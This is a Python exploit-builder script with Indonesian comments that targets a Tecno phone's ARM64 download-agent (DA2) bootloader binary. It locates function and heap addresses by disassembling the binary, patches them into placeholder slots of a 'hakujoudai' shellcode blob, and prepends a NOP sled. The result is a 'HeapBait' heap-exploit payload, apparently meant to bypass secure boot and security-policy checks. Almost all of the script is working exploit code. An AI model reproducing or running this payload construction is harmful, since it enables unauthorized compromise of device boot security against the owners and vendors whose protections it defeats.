# Extract HeapBait params dari da2_tecno.bin (ARM64 @0x40000000)
# Heap/dpc di-hardcode dari decompile Ghidra (FUN_4000c244/FUN_4000c8d4)
# Sisanya via capstone string-xref, boundary function dari funcs_da2.txt
import struct, os
from capstone import Cs, CS_ARCH_ARM64, CS_MODE_LITTLE_ENDIAN

HERE = os.path.dirname(os.path.abspath(__file__))
DA2 = os.path.join(HERE, "da2_tecno.bin")
BASE = 0x40000000
data = open(DA2, "rb").read()

md = Cs(CS_ARCH_ARM64, CS_MODE_LITTLE_ENDIAN)
md.detail = True

# function entries dari Ghidra DumpFuncs.java
_funcs = []
for line in open(os.path.join(HERE, "funcs_da2.txt")):
    a = line.split("\t")[0].strip()
    if a:
        _funcs.append(int(a, 16))
_funcs.sort()

def func_start(va):
    """entry function yang mengandung VA ini"""
    cur = None
    for f in _funcs:
        if f > va:
            break
        cur = f
    return cur

_cache = {}
def insn(off):
    if off not in _cache:
        try:
            _cache[off] = next(md.disasm(data[off:off+4], BASE + off))
        except StopIteration:
            _cache[off] = None
    return _cache[off]

def find_str(s):
    off = data.find(s if isinstance(s, bytes) else s.encode())
    if off < 0:
        raise RuntimeError(f"string not found: {s!r}")
    return off

def adrp_add_va(off):
    i = insn(off)
    if i is None or i.mnemonic != "adrp":
        return None
    rd = i.operands[0].reg
    page = i.operands[1].imm
    for o in range(off + 4, off + 0x28, 4):
        j = insn(o)
        if j is None:
            continue
        if j.mnemonic == "add" and len(j.operands) == 3 and \
           j.operands[0].reg == rd and j.operands[1].reg == rd and \
           j.operands[2].type == 2:
            return page + j.operands[2].imm
        if j.mnemonic == "adrp":
            break
    return None

def find_xref(s, nth=0):
    va = BASE + find_str(s)
    hits = []
    for off in range(0, len(data) - 4, 4):
        i = insn(off)
        if i is not None and i.mnemonic == "adrp" and adrp_add_va(off) == va:
            hits.append(off)
    if not hits:
        raise RuntimeError(f"no xref to {s!r}")
    return hits[nth]

def next_bl(off):
    for o in range(off, len(data) - 4, 4):
        i = insn(o)
        if i is not None and i.mnemonic == "bl":
            return o
    raise RuntimeError("no bl found")

def bl_target(off):
    return insn(off).operands[0].imm

def u32(off):
    return struct.unpack_from("<I", data, off)[0]

params = {}

# ---- heap params (diverifikasi dari decompile FUN_4000c8d4) ----
# FUN_4000c244 -> FUN_4000c8d4(0x4009f180, 0x32000000)
params["heap_base"] = 0x4009F180
params["heap_size"] = 0x32000000
params["theheap"]   = 0x40090138          # heap struct (DAT_40090138..)

# ---- dpc_addr: "@Protocol: DPC CALL" -> get_dpc (bl ke-2) -> adrp+add - 8 ----
x_dpc = find_xref("\n@Protocol: DPC CALL\n")
g = bl_target(next_bl(next_bl(x_dpc) + 4)) - BASE
o = g
if u32(o) in (0xD503211F, 0xD503215F, 0xD503237F, 0xD50323FF):
    o += 4
i = insn(o)
assert i.mnemonic == "adrp", f"get_dpc first insn {i.mnemonic}"
rd, page = i.operands[0].reg, i.operands[1].imm
for o2 in range(o + 4, o + 0x40, 4):
    j = insn(o2)
    if j is not None and j.mnemonic == "add" and len(j.operands) == 3 and \
       j.operands[0].reg == rd and j.operands[1].reg == rd:
        params["dpc_addr"] = page + j.operands[2].imm - 8
        break
else:
    raise RuntimeError("dpc_addr add not found")

# ---- hakujoudai params ----
x = find_xref("Download host file:%s")
params["download"] = func_start(BASE + x)

x = find_xref("CMD:REBOOT")
params["reg_cmd"] = bl_target(next_bl(x))
params["secure_cmds"] = func_start(BASE + x)

x = find_xref("Bad %s")
b1 = next_bl(x)
params["free"] = bl_target(next_bl(b1 + 4))
params["load_str"] = func_start(BASE + x)

# da/arg/* node getter (FUN_40013cf0) — diverifikasi di beberapa call site
x = find_xref("da/arg/source_file")
params["get_node"] = bl_target(next_bl(x))

params["cmd_loop"] = func_start(BASE + x_dpc)

# uart base: adrp xN,page + ldr wRt,[xN,#imm] tepat sebelum pattern
off = data.find(bytes.fromhex("a9ff2f36"))
uart = None
if off >= 0:
    for so in range(off - 0x10, off, 4):
        j = insn(so)
        if j is None or j.mnemonic != "adrp":
            continue
        rd4, page4 = j.operands[0].reg, j.operands[1].imm
        nxt = u32(so + 4)
        if (nxt & 0xFFC00000) == 0xB9400000 and ((nxt >> 5) & 0x1F) == rd4:
            ptr = page4 + (((nxt >> 10) & 0xFFF) << 2)
            uart = struct.unpack_from("<I", data, ptr - BASE)[0]
            break
params["uart"] = uart or 0x11001000

# ---- patch params ----
x = func_start(BASE + find_xref("==========security policy==========")) - BASE
b2 = next_bl(next_bl(x) + 4)          # bl ke-2 dari func start = verify
b3 = next_bl(b2 + 4)                  # download
b4 = next_bl(b3 + 4)                  # hash_bind
params["vfy_pol"] = bl_target(b2)
params["dl_pol"] = bl_target(b3)
params["hash_bind"] = bl_target(b4)

x = find_xref("[SBC] sbc_en = %d\n")
params["get_hw_sbc"] = bl_target(next_bl(next_bl(x) + 4))

vfy_sla = 0
for s in ("SLA EMSG Received.\n", "cust_security_verify_sec_policy"):
    try:
        vfy_sla = func_start(BASE + find_xref(s)) or 0
        break
    except RuntimeError:
        continue
params["vfy_sla"] = vfy_sla

print("== HeapBait params (da2_tecno) ==")
for k, v in params.items():
    print(f"  {k:12s} = 0x{v:X}" if isinstance(v, int) else f"  {k:12s} = {v}")
assert all(isinstance(v, int) for v in params.values()), "param kosong!"

# ---- build payload ----
HAKU = os.path.join(HERE, "..", "core", "payloads", "hakujoudai.bin")
h = open(HAKU, "rb").read()
assert h[:11] == b"PENUMBRAV6P"
a64_off = struct.unpack_from("<I", h, 24)[0] + 8
a64_len = struct.unpack_from("<I", h, 28)[0] - 8
blob = bytearray(h[a64_off:a64_off + a64_len])

patches = {
    b"\x11\x11\x11\x11": params["reg_cmd"],
    b"\x22\x22\x22\x22": params["cmd_loop"],
    b"\x33\x33\x33\x33": params["theheap"],
    b"\x44\x44\x44\x44": params["download"],
    b"\x55\x55\x55\x55": params["free"],
    b"\x66\x66\x66\x66": params["get_node"],
    b"\x77\x77\x77\x77": params["load_str"],
    b"\x88\x88\x88\x88": params["uart"],
}
for needle, val in patches.items():
    idx = blob.find(needle)
    assert idx >= 0, f"placeholder {needle.hex()} not found"
    blob[idx:idx + 4] = val.to_bytes(4, "little")
    print(f"patch {needle.hex()} @blob+0x{idx:x} = 0x{val:X}")

# sled heap/10 = 80MB di device ini (heap 800MB) — AIO handler choke pas
# verify buffer segitu (S2 crash). 8MB cukup buat absorb alamat tebakan.
sled_size = min(params["heap_size"] // 10, 0x800000)
nop_count = sled_size // 4
shellcode_addr = int(params["heap_base"] + sled_size * 0.95) & ~3
payload = b"\x1f\x20\x03\xd5" * nop_count + bytes(blob)

print(f"sled=0x{sled_size:x} shellcode_addr=0x{shellcode_addr:x} "
      f"payload=0x{len(payload):x}")

out = os.path.join(HERE, "hb_payload.bin")
open(out, "wb").write(payload)
print("payload ->", out)

outp = os.path.join(HERE, "hb_params.py")
with open(outp, "w") as f:
    f.write("# auto-generated by extract_heapbait.py (da2_tecno)\n")
    for k, v in params.items():
        f.write(f"{k.upper()} = 0x{v:X}\n")
    f.write(f"SHELLCODE_ADDR = 0x{shellcode_addr:X}\n")
print("params ->", outp)
